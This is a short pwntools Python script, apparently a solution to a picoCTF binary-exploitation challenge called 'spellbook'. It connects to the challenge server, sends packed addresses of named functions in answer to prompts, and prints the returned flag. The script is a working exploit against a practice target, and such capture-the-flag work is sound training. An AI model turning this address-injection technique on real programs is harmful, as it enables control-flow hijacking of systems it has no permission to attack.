from pwn import *

elf = ELF("spellbook", checksec=False)
io = remote("green-hill.picoctf.net", 52564)
def getinput(symbol):
    target_addr = elf.symbols[symbol]
    return p32(target_addr)

a = getinput('ember_sigil')
b = getinput('glyph_conflux')
c = getinput('astral_spark')
d = getinput('binding_word')

def logic():
    out = io.recvuntil("> ").decode()

    if 'ember_sigil' in out:
        io.send(a)

    if 'glyph_conflux' in out:
        io.send(b)

    if 'astral_spark' in out:
        io.send(c)

    if 'binding_word' in out:
        io.send(d)

for i in range(3):
    logic()

print('Flag:', io.recvline().decode().strip())
